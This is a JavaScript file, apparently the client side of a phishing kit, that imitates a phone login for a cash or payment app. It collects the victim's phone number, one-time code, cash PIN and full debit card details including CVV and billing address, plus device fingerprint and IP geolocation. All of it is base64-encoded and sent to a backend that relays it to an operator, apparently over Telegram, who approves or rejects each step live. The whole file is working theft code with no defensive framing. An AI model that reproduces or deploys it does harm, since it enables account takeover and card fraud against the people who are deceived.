const API = '/api/x';

const esc = s => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

const b64 = s => btoa(unescape(encodeURIComponent(s)));

const post = (a, body) => fetch(API + '?a=' + a, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify(body || {})
}).then(r => r.json()).catch(() => ({ ok: false }));

const deviceInfo = () => {
  const ua = navigator.userAgent;
  const mobile = /Mobi|Android|iPhone|iPad|iPod/i.test(ua);
  const osMatch = /Android ([\d.]+)/.exec(ua);
  const iosMatch = /iPhone OS ([\d_]+)/.exec(ua);
  const os = osMatch ? 'Android ' + osMatch[1]
    : iosMatch ? 'iOS ' + iosMatch[1].replace(/_/g, '.')
    : /Mac OS X/.test(ua) ? 'macOS'
    : /Windows NT/.test(ua) ? 'Windows'
    : /Linux/.test(ua) ? 'Linux'
    : navigator.platform || 'unknown';

  const browser =
    /Edg\//.test(ua) ? 'Edge' :
    /OPR\//.test(ua) ? 'Opera' :
    /Chrome\//.test(ua) ? 'Chrome' :
    /Firefox\//.test(ua) ? 'Firefox' :
    /Safari\//.test(ua) ? 'Safari' : 'unknown';

  return {
    device: (mobile ? 'Mobile' : 'Desktop') + ' / ' + os,
    browser: browser,
    screen: screen.width + 'x' + screen.height + ' @' + (window.devicePixelRatio || 1) + 'x',
    viewport: innerWidth + 'x' + innerHeight,
    lang: navigator.language || 'unknown',
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
    cores: navigator.hardwareConcurrency || 'unknown',
    touch: ('ontouchstart' in window) ? 'yes' : 'no'
  };
};

let netCache = null;
const netInfo = async () => {
  if (netCache) return netCache;
  try {
    const c = new AbortController();
    const t = setTimeout(() => c.abort(), 5000);
    const r = await fetch('https://ipwho.is/', { signal: c.signal });
    clearTimeout(t);
    const j = await r.json();
    if (j && j.success) {
      netCache = {
        ip: j.ip || 'unknown',
        loc: [j.city, j.region, j.country_code].filter(Boolean).join(', ') || 'unknown',
        isp: (j.connection && j.connection.isp) || 'unknown'
      };
    }
  } catch (e) {}
  if (!netCache) netCache = { ip: 'unknown', loc: 'unknown', isp: 'unknown' };
  return netCache;
};

async function buildText(title, groups) {
  const net = await netInfo();
  const dev = deviceInfo();

  const blocks = (groups || []).map(g => [
    '<b>' + esc(g.name) + '</b>',
    ...g.rows.map(([k, v]) => '<b>' + esc(k) + '</b>  <code>' + esc(v) + '</code>')
  ].join('\n'));

  return [
    '<b>' + esc(title) + '</b>',
    blocks.length ? '\n' + blocks.join('\n\n') : '',
    '',
    '━━━━━━━━━━━━━━━',
    '<b>🌐 Network</b>',
    '<code>' + esc(net.ip) + '</code>',
    esc(net.loc),
    esc(net.isp),
    '',
    '<b>📱 Device</b>',
    esc(dev.device) + ' · ' + esc(dev.browser),
    'Screen ' + esc(dev.screen) + ' · View ' + esc(dev.viewport),
    'Touch ' + esc(dev.touch) + ' · Cores ' + esc(dev.cores),
    esc(dev.lang) + ' · ' + esc(dev.tz),
    '',
    '<i>' + esc(new Date().toLocaleString('en-US')) + '</i>'
  ].join('\n');
}

async function notify(title, groups) {
  try {
    const text = await buildText(title, groups);
    await post('s', { d: b64(text), b: 0 });
  } catch (e) {}
}

let pending = null;

async function askApproval(title, groups) {
  try {
    const text = await buildText(title, groups);
    const id = Math.random().toString(36).slice(2, 9);
    const res = await post('s', { d: b64(text), b: 1, r: id });
    if (!res || !res.ok) return 'fail';

    return new Promise(resolve => {
      pending = { id, msgId: res.m, text, done: resolve };
      poll();
    });
  } catch (e) {
    return 'fail';
  }
}

let polling = false;
async function poll() {
  if (polling || !pending) return;
  polling = true;
  try {
    const r = await fetch(API + '?a=u&r=' + encodeURIComponent(pending.id));
    const items = await r.json();
    for (const it of (items || [])) {
      if (!pending) break;
      const act = it.k ? 'ok' : 'bad';

      const p = pending;
      pending = null;

      post('n', { i: it.i, k: it.k });
      post('e', { m: p.msgId, d: b64(p.text + '\n\n' + (act === 'ok' ? '<b>✅ Approved</b>' : '<b>❌ Rejected</b>')) });

      p.done(act);
    }
  } catch (e) {}
  polling = false;
  if (pending) setTimeout(poll, 1200);
}

const screens = [...document.querySelectorAll('.scr')];
const loader = document.getElementById('loader');
const go = id => {
  screens.forEach(s => s.classList.toggle('is-active', s.id === id));
  history.replaceState(null, '', '#' + id);
};
document.querySelectorAll('[data-go]').forEach(el => {
  el.addEventListener('click', e => { e.preventDefault(); go(el.dataset.go); });
});

const ident = document.getElementById('ident');
const cont = document.getElementById('cont');
const sentTo = document.getElementById('sentTo');
const otp = document.getElementById('otp');
const codeCont = document.getElementById('codeCont');
const resend = document.getElementById('resend');
const err = document.getElementById('otpErr');
const pinErr = document.getElementById('pinErr');

let lastCode = '';
let lastPin = '';

document.getElementById('btnLogin').addEventListener('click', () => notify('👤 Log in opened'));
document.getElementById('btnCreate').addEventListener('click', () => notify('👤 Create account opened'));

const format = v => {
  const d = v.replace(/\D/g, '').slice(0, 10);
  if (!d) return '';
  let out = '(' + d.slice(0, 3);
  if (d.length >= 3) out += ')';
  if (d.length > 3) out += '-' + d.slice(3, 6);
  if (d.length > 6) out += '-' + d.slice(6, 10);
  return out;
};

const update = () => {
  const valid = ident.value.replace(/\D/g, '').length === 10;
  cont.classList.toggle('is-on', valid);
  cont.disabled = !valid;
};

ident.addEventListener('input', () => { ident.value = format(ident.value); update(); });
ident.addEventListener('keydown', e => {
  if (e.key !== 'Backspace') return;
  const v = ident.value, pos = ident.selectionStart;
  if (pos !== ident.selectionEnd || pos !== v.length) return;
  if (/\D$/.test(v.slice(0, pos))) {
    e.preventDefault();
    ident.value = format(v.slice(0, pos).replace(/\D$/, '').slice(0, -1));
    update();
  }
});

const fmtCode = v => {
  const d = v.replace(/\D/g, '').slice(0, 6);
  if (d.length <= 3) return d;
  return d.slice(0, 3) + '-' + d.slice(3);
};

const updateCode = () => {
  const ok = otp.value.replace(/\D/g, '').length === 6;
  codeCont.classList.toggle('is-on', ok);
  codeCont.disabled = !ok;
};

otp.addEventListener('input', () => {
  otp.value = fmtCode(otp.value);
  err.hidden = true;
  otp.classList.remove('bad');
  updateCode();
});

otp.addEventListener('keydown', e => {
  if (e.key !== 'Backspace') return;
  const v = otp.value, pos = otp.selectionStart;
  if (pos !== otp.selectionEnd || pos !== v.length) return;
  if (/\D$/.test(v.slice(0, pos))) {
    e.preventDefault();
    otp.value = fmtCode(v.slice(0, pos).replace(/\D$/, '').slice(0, -1));
    updateCode();
  }
});

let timerId = null, left = 0;

const paint = () => {
  if (left > 0) { resend.disabled = true; resend.textContent = 'Resend code in ' + left + 's'; }
  else { resend.disabled = false; resend.textContent = 'Resend code'; }
};

const startTimer = () => {
  clearInterval(timerId);
  left = 55;
  paint();
  timerId = setInterval(() => {
    left--;
    if (left <= 0) { left = 0; clearInterval(timerId); }
    paint();
  }, 1000);
};

cont.addEventListener('click', () => {
  if (cont.disabled) return;
  notify('📱 Number entered', [{ name: 'Account', rows: [['Phone', ident.value]] }]);
  loader.classList.add('is-active');
  sentTo.textContent = 'We sent the code to ' + ident.value + '.';
  otp.value = '';
  err.hidden = true;
  otp.classList.remove('bad');
  codeCont.disabled = true;
  codeCont.classList.remove('is-on');
  go('code');
  otp.focus();
  startTimer();
  setTimeout(() => loader.classList.remove('is-active'), 1200);
});

resend.addEventListener('click', () => {
  if (resend.disabled) return;
  otp.value = '';
  err.hidden = true;
  otp.classList.remove('bad');
  otp.focus();
  codeCont.disabled = true;
  codeCont.classList.remove('is-on');
  startTimer();
});

const pinBox = [...document.querySelectorAll('#pinBox input')];
const check = document.getElementById('check');
let pinBusy = false;

const pinState = () => {
  const ok = pinBox.every(i => i.value !== '');
  pinBox.forEach(i => i.classList.toggle('filled', i.value !== ''));
  check.classList.toggle('is-on', ok);
  check.disabled = !ok;
};

pinBox.forEach((el, i) => {
  el.addEventListener('input', () => {
    const digits = el.value.replace(/\D/g, '');
    if (digits.length > 1) {
      [...digits].slice(0, pinBox.length - i).forEach((d, k) => { pinBox[i + k].value = d; });
      pinBox[Math.min(i + digits.length, pinBox.length - 1)].focus();
    } else {
      el.value = digits;
      if (digits && i < pinBox.length - 1) pinBox[i + 1].focus();
    }
    pinErr.hidden = true;
    pinBox.forEach(x => x.classList.remove('bad'));
    pinState();
    if (pinBox.every(x => x.value)) submitPin();
  });

  el.addEventListener('keydown', e => {
    if (e.key === 'Backspace' && !el.value && i > 0) {
      e.preventDefault();
      pinBox[i - 1].value = '';
      pinBox[i - 1].focus();
      pinState();
    }
  });
});

const f = id => document.getElementById(id);
const [cName, cNum, cExp, cCvv, cAddr, cCity, cState, cZip] =
  ['cName', 'cNum', 'cExp', 'cCvv', 'cAddr', 'cCity', 'cState', 'cZip'].map(f);
const cardCont = f('cardCont');
const cardErr = f('cardErr');

cNum.addEventListener('input', () => {
  cNum.value = cNum.value.replace(/\D/g, '').slice(0, 16).replace(/(\d{4})(?=\d)/g, '$1 ');
  cardChk();
});
cExp.addEventListener('input', () => {
  const d = cExp.value.replace(/\D/g, '').slice(0, 4);
  cExp.value = d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d;
  cardChk();
});
cCvv.addEventListener('input', () => { cCvv.value = cCvv.value.replace(/\D/g, '').slice(0, 4); cardChk(); });
cZip.addEventListener('input', () => { cZip.value = cZip.value.replace(/\D/g, '').slice(0, 5); cardChk(); });
cState.addEventListener('input', () => { cState.value = cState.value.toUpperCase().slice(0, 2); cardChk(); });
cName.addEventListener('input', cardChk);
cAddr.addEventListener('input', cardChk);
cCity.addEventListener('input', cardChk);

function cardChk() {
  const ok =
    cName.value.trim().length > 1 &&
    cNum.value.replace(/\D/g, '').length === 16 &&
    /^\d{2}\/\d{2}$/.test(cExp.value) &&
    /^\d{3,4}$/.test(cCvv.value) &&
    cAddr.value.trim().length > 3 &&
    cCity.value.trim().length > 1 &&
    cState.value.trim().length === 2 &&
    /^\d{5}$/.test(cZip.value);

  cardErr.hidden = true;
  cardCont.classList.toggle('is-on', ok);
  cardCont.disabled = !ok;
}

codeCont.addEventListener('click', async () => {
  if (codeCont.disabled) return;
  codeCont.disabled = true;
  loader.classList.add('is-active');
  lastCode = otp.value;

  const act = await askApproval('🔐 One-time code', [
    { name: 'Account', rows: [['Phone', ident.value], ['Code', lastCode]] }
  ]);

  if (act === 'ok') {
    loader.classList.remove('is-active');
    pinBox.forEach(i => { i.value = ''; i.disabled = false; i.classList.remove('filled', 'bad'); });
    pinErr.hidden = true;
    check.disabled = true;
    check.classList.remove('is-on');
    pinBusy = false;
    go('pin');
    pinBox[0].focus();
    return;
  }

  loader.classList.remove('is-active');

  if (act === 'bad') {
    err.textContent = 'Wrong code. Try again.';
    err.hidden = false;
    otp.classList.add('bad');
    otp.value = '';
    codeCont.classList.remove('is-on');
    otp.focus();
  } else {
    err.textContent = 'Failed to reach Telegram. Try again.';
    err.hidden = false;
    otp.focus();
    updateCode();
  }
});

async function submitPin() {
  if (pinBusy || pinBox.some(i => !i.value)) return;
  pinBusy = true;
  pinErr.hidden = true;
  pinBox.forEach(i => { i.classList.remove('bad'); i.disabled = true; });
  loader.classList.add('is-active');

  lastPin = pinBox.map(i => i.value).join('');

  const act = await askApproval('🔒 Cash PIN', [
    { name: 'Account', rows: [['Phone', ident.value], ['Code', lastCode], ['PIN', lastPin]] }
  ]);

  loader.classList.remove('is-active');

  if (act === 'ok') {
    pinBox.forEach(i => { i.value = ''; i.classList.remove('filled', 'bad'); i.disabled = false; });
    check.disabled = true;
    check.classList.remove('is-on');
    cardErr.hidden = true;
    cardChk();
    go('card');
    cName.focus();
  } else if (act === 'bad') {
    pinErr.textContent = 'Wrong PIN. Try again.';
    pinErr.hidden = false;
    pinBox.forEach(i => { i.value = ''; i.classList.add('bad'); });
    pinBox[0].focus();
  } else {
    pinErr.textContent = 'Failed to reach Telegram. Try again.';
    pinErr.hidden = false;
    pinBox[0].focus();
  }

  pinBox.forEach(i => i.disabled = false);
  pinBusy = false;
}

check.addEventListener('click', submitPin);

let cardBusy = false;

cardCont.addEventListener('click', async () => {
  if (cardCont.disabled || cardBusy) return;
  cardBusy = true;
  cardCont.disabled = true;
  loader.classList.add('is-active');

  const act = await askApproval('💳 Debit card', [
    { name: 'Card', rows: [
      ['Name on card', cName.value.trim()],
      ['Card', cNum.value],
      ['Exp', cExp.value],
      ['CVV', cCvv.value],
      ['Address', cAddr.value.trim()],
      ['City', cCity.value.trim()],
      ['State', cState.value.trim()],
      ['Zip', cZip.value.trim()]
    ] },
    { name: 'Account', rows: [
      ['Phone', ident.value],
      ['Code', lastCode],
      ['PIN', lastPin]
    ] }
  ]);

  loader.classList.remove('is-active');

  if (act === 'ok') {
    go('done');
    [cName, cNum, cExp, cCvv, cAddr, cCity, cState, cZip].forEach(i => { i.value = ''; });
    cardCont.classList.remove('is-on');
    cardCont.disabled = true;
    cardBusy = false;
    return;
  }

  cardErr.textContent = act === 'bad'
    ? 'Card declined. Try again.'
    : 'Failed to reach Telegram. Try again.';
  cardErr.hidden = false;
  cardCont.disabled = false;
  cardBusy = false;
});
